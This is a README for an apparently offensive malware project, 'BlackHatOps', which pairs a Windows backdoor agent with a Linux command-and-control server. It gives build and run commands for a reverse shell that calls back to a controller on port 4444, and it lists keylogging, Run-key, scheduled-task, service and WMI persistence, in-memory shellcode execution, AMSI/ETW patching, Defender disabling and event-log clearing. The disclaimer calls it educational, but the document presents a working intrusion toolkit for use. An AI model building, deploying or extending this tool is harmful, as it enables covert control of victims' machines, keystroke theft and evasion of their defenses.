# BlackHatOps - Main Project

**Educational / authorized-testing proof of concept.** This directory contains
a two-part remote-command tool:

- `server.c` — POSIX/Linux controller that listens for an agent and sends
  commands.
- `backdoor.c` — Windows agent that connects back to the controller and
  executes commands.
- `protocol.h` — shared framing, XOR keys, and size limits.

> **Warning**: Only run this on systems you own or have explicit written
> permission to test. The agent includes persistence, defense-evasion, and
> event-log-clearing routines that modify the host. Use isolated virtual
> machines that you can snapshot and restore.

## Protocol

Frames are `[type:1][payload_length:4 LE][payload]`:

| Type | Value | Direction | Payload |
|------|-------|-----------|---------|
| `BHO_FRAME_CMD` | 1 | server → agent | command bytes XOR `0x25` |
| `BHO_FRAME_RSP` | 2 | agent → server | response bytes XOR `0x37` |
| `BHO_FRAME_KEY` | 3 | agent → server | one key byte XOR `0x37` |

XOR is **obfuscation, not encryption**: there is no authentication,
integrity protection, or replay protection. Any host that can reach the
controller port can speak the protocol.

## Build

From the repository root:

```bash
make linux      # build/server, build/socket_server (POSIX)
make windows    # build/backdoor.exe (MinGW cross-compile)
```

Or directly:

```bash
# Controller (Linux/POSIX)
gcc -Wall -Wextra -O2 -std=c11 -o server server.c

# Agent (Windows, MinGW-w64)
x86_64-w64-mingw32-gcc -Wall -Wextra -O2 -std=c11 -o backdoor.exe backdoor.c -lws2_32
```

On Windows with MSYS2/MinGW use `gcc` in place of
`x86_64-w64-mingw32-gcc`.

## Usage

1. Start the controller:

   ```bash
   ./server [port]        # default port: 4444
   ```

2. Start the agent on the Windows target:

   ```powershell
   backdoor.exe [host] [port]
   ```

   Defaults: host `192.168.1.52`, port `4444`. The default host can be
   overridden at compile time with
   `-DBHO_DEFAULT_SERVER_IP=\"192.0.2.10\"`.

3. At the `SHELL$:` prompt, enter commands:

   - `whoami`, `dir`, etc. — run through `_popen` on the agent and return
     output.
   - `cd <directory>` — change the agent's working directory.
   - `keylog` — start the keylogger thread (key events arrive as
     `[key] ...` on the controller).
   - `persist` — attempt Run-key, scheduled-task, service, and WMI
     persistence.
   - `inject` — run the XOR-obfuscated sample payload (currently a
     non-executable demo byte string; see `ExecuteEncryptedShellcode`).
   - `exploit` — run the exploit chain (shellcode demo + cleanup helpers).
   - `stealth` — apply the bundled evasion helpers.
   - `q` — send quit and close the session.

## Features

- Reverse TCP connection with up to five connection attempts.
- Command shell with output framing.
- Persistence helpers (HKCU Run key, `schtasks`, service install, WMI
  subscription).
- Keylogger thread over `GetAsyncKeyState`.
- In-memory payload execution helper using `NtAllocateVirtualMemory`,
  decrypt-in-place, `VirtualProtect(PAGE_EXECUTE_READ)`, then
  `CreateThread`.
- Defense-evasion helpers: ETW/AMSI patching, Defender toggles, event-log
  clearing.

## Security notes / known limitations

- `AtomBombingInjection` is a stub and performs no injection.
- The "encrypted payload" is a 32-byte placeholder and does **not** run
  useful code. Generate your own payload if you are testing in your lab.
- `ProcessMasquerade` does not modify the PEB image path in the current
  implementation.
- `server.c` builds warning-free with `-Wall -Wextra -O2 -std=c11` and was
  exercised end-to-end on Linux against a mock agent (commands, XOR-coded
  responses, and keylog frames). It ignores `SIGPIPE`, so a dropped agent
  connection does not terminate the controller.
- The agent writes commands through `_popen` without input validation; a
  controller compromise is equivalent to code execution on the agent.

## Prerequisites

- **Controller**: GCC and a POSIX environment (Linux/WSL/MSYS2).
- **Agent**: MinGW-w64 with `-lws2_32`.
  - Ubuntu/Debian: `sudo apt install gcc-mingw-w64`
  - MSYS2: `pacman -S mingw-w64-x86_64-gcc`

## Legal note

Use only on systems you own or have explicit written permission to test.
Unauthorized use is illegal and unethical. The authors are not responsible
for misuse or damage.
